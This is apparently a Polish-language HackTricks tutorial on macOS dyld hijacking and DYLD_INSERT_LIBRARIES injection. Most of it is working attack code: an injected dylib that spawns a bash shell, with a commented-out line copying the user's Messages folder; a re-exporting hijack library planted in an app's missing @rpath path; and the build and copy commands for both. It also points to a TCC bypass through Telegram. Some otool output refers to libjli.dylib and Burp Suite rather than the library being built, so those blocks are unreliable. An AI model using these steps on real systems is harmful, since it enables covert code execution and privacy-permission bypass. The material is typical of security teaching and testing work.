# <span class="translation-source-anchor" id="macos-dyld-hijacking-i-dyld_insert_libraries"></span><span class="translation-source-anchor" id="macos-dyld-hijacking--dyld_insert_libraries"></span>Przejęcie dyld w macOS i DYLD_INSERT_LIBRARIES

{{#include ../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="dyld_insert_libraries-basic-example"></span>Podstawowy przykład DYLD_INSERT_LIBRARIES

**Biblioteka do wstrzyknięcia**, aby uruchomić powłokę:

```c
// gcc -dynamiclib -o inject.dylib inject.c

#include <syslog.h>
#include <stdio.h>
#include <unistd.h>
#include <stdlib.h>
__attribute__((constructor))

void myconstructor(int argc, const char **argv)
{
    syslog(LOG_ERR, "[+] dylib injected in %s\n", argv[0]);
    printf("[+] dylib injected in %s\n", argv[0]);
    execv("/bin/bash", 0);
    //system("cp -r ~/Library/Messages/ /tmp/Messages/");
}
```

Binarny plik do zaatakowania:

```c
// gcc hello.c -o hello
#include <stdio.h>

int main()
{
    printf("Hello, World!\n");
    return 0;
}
```

Iniekcja:

```bash
DYLD_INSERT_LIBRARIES=inject.dylib ./hello
```

## <span class="translation-source-anchor" id="przykład-dyld-hijacking"></span><span class="translation-source-anchor" id="dyld-hijacking-example"></span>Przykład przejęcia Dyld

Docelowy podatny plik binarny to `/Applications/VulnDyld.app/Contents/Resources/lib/binary`.

{{#tabs}}
{{#tab name="entitlements"}}

<pre class="language-bash" data-overflow="wrap"><code class="lang-bash">codesign -dv --entitlements :- "/Applications/VulnDyld.app/Contents/Resources/lib/binary"
<strong>[...]com.apple.security.cs.disable-library-validation[...]
</strong></code></pre>

{{#endtab}}

{{#tab name="LC_RPATH"}}

```bash
# Check where are the @rpath locations
otool -l "/Applications/VulnDyld.app/Contents/Resources/lib/binary" | grep LC_RPATH -A 2
          cmd LC_RPATH
      cmdsize 32
         path @loader_path/. (offset 12)
--
          cmd LC_RPATH
      cmdsize 32
         path @loader_path/../lib2 (offset 12)
```

{{#endtab}}

{{#tab name="@rpath"}}

```bash
# Check libraries loaded using @rpath and the versions used
otool -l "/Applications/VulnDyld.app/Contents/Resources/lib/binary" | grep "@rpath" -A 3
         name @rpath/lib.dylib (offset 24)
   time stamp 2 Thu Jan  1 01:00:02 1970
      current version 1.0.0
compatibility version 1.0.0
# Check the versions
```

{{#endtab}}
{{#endtabs}}

Na podstawie wcześniejszych informacji wiemy, że **nie sprawdza podpisu załadowanych bibliotek** i **próbuje załadować bibliotekę z**:

- `/Applications/VulnDyld.app/Contents/Resources/lib/lib.dylib`
- `/Applications/VulnDyld.app/Contents/Resources/lib2/lib.dylib`

Jednak pierwsza z nich nie istnieje:

```bash
pwd
/Applications/VulnDyld.app

find ./ -name lib.dylib
./Contents/Resources/lib2/lib.dylib
```

Zatem można ją przejąć! Utwórz bibliotekę, która **wykonuje dowolny kod i eksportuje te same funkcjonalności** co prawdziwa biblioteka, ponownie ją eksportując. I pamiętaj, aby skompilować ją z oczekiwanymi wersjami:

```objectivec:lib.m
#import <Foundation/Foundation.h>

__attribute__((constructor))
void custom(int argc, const char **argv) {
    NSLog(@"[+] dylib hijacked in %s", argv[0]);
}
```

Skompiluj to:

```bash
gcc -dynamiclib -current_version 1.0 -compatibility_version 1.0 -framework Foundation /tmp/lib.m -Wl,-reexport_library,"/Applications/VulnDyld.app/Contents/Resources/lib2/lib.dylib" -o "/tmp/lib.dylib"
# Note the versions and the reexport
```

Ścieżka reeksportu utworzona w bibliotece jest względna względem loadera; zmieńmy ją na bezwzględną ścieżkę do biblioteki, którą chcemy wyeksportować:

```bash
#Check relative
otool -l /tmp/lib.dylib| grep REEXPORT -A 2
         cmd LC_REEXPORT_DYLIB
         cmdsize 48
         name @rpath/libjli.dylib (offset 24)

#Change the location of the library absolute to absolute path
install_name_tool -change @rpath/lib.dylib "/Applications/VulnDyld.app/Contents/Resources/lib2/lib.dylib" /tmp/lib.dylib

# Check again
otool -l /tmp/lib.dylib| grep REEXPORT -A 2
          cmd LC_REEXPORT_DYLIB
      cmdsize 128
         name /Applications/Burp Suite Professional.app/Contents/Resources/jre.bundle/Contents/Home/lib/libjli.dylib (offset 24)
```

Na koniec po prostu skopiuj go do **przejętej lokalizacji**:

```bash
cp lib.dylib "/Applications/VulnDyld.app/Contents/Resources/lib/lib.dylib"
```

I **uruchom** plik binarny i sprawdź, czy **biblioteka została załadowana**:

<pre class="language-context"><code class="lang-context">"/Applications/VulnDyld.app/Contents/Resources/lib/binary"
<strong>2023-05-15 15:20:36.677 binary[78809:21797902] [+] dylib hijacked in /Applications/VulnDyld.app/Contents/Resources/lib/binary
</strong>Usage: [...]
</code></pre>

> [!TIP]
> Dobry opis tego, jak wykorzystać tę lukę do nadużycia uprawnień Telegrama do korzystania z kamery, można znaleźć tutaj: [https://danrevah.github.io/2023/05/15/CVE-2023-26818-Bypass-TCC-with-Telegram/](https://danrevah.github.io/2023/05/15/CVE-2023-26818-Bypass-TCC-with-Telegram/) <sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="bigger-scale"></span>Większa skala

Jeśli planujesz próbować wstrzykiwać biblioteki do nieoczekiwanych plików binarnych, możesz sprawdzać komunikaty zdarzeń, aby dowiedzieć się, kiedy biblioteka jest ładowana do procesu (w tym przypadku usuń printf i uruchamianie `/bin/bash`).

```bash
sudo log stream --style syslog --predicate 'eventMessage CONTAINS[c] "[+] dylib"'
```

## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [CVE-2023-26818 - Omijanie TCC za pomocą Telegrama w macOS](https://danrevah.github.io/2023/05/15/CVE-2023-26818-Bypass-TCC-with-Telegram/)

{{#include ../../../../banners/hacktricks-training.md}}
